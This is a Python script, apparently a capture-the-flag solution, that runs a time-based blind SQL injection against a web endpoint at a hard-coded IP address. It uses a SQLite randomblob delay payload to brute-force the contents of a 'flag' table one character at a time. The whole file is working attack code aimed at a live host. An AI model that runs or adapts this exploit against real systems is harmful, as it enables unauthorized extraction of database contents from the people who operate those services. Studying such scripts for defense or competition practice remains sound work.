import requests
import time
import string

def blind_sql_injection():
    base_url = "http://31.207.77.216:4005/check"
    result = ""
    
    alphabet = "_{}" + string.ascii_letters + string.digits
    
    # Брутфорсим по одному символу
    position = 1
    while True:
        found_char = False
        
        for char in alphabet:
            print(f"Checking: {char}")
            # Time-based payload: если символ совпадает, выполняется задержка
            payload = f"1 AND (SELECT hex(substr(flag,{position},1)) FROM flag LIMIT 1) = hex('{char}') AND (SELECT randomblob(1000000000))--"
            
            time.sleep(1)
            start_time = time.time()
            
            try:
                response = requests.get(base_url, params={'number': payload}, timeout=10)
                response_time = time.time() - start_time
                print(f"Response time: {response_time}")
                
                # Если ответ пришел дольше 3 секунд - значит задержка сработала
                if response_time >= 2.5:
                    result += char
                    print(f"Found: {result}")
                    found_char = True
                    break
                    
            except requests.exceptions.Timeout:
                # Таймаут = задержка сработала
                result += char
                print(f"Found: {result}")
                found_char = True
                break
                
            except Exception as e:
                print(f"Error: {e}")
                continue
        
        # Если символ не найден, возможно это конец строки
        if not found_char:
            print("No more characters found")
            break
            
        position += 1
    
    return result


if __name__ == "__main__":
    print("Starting search...")
    flag = blind_sql_injection()
    print(f"Final flag: {flag}")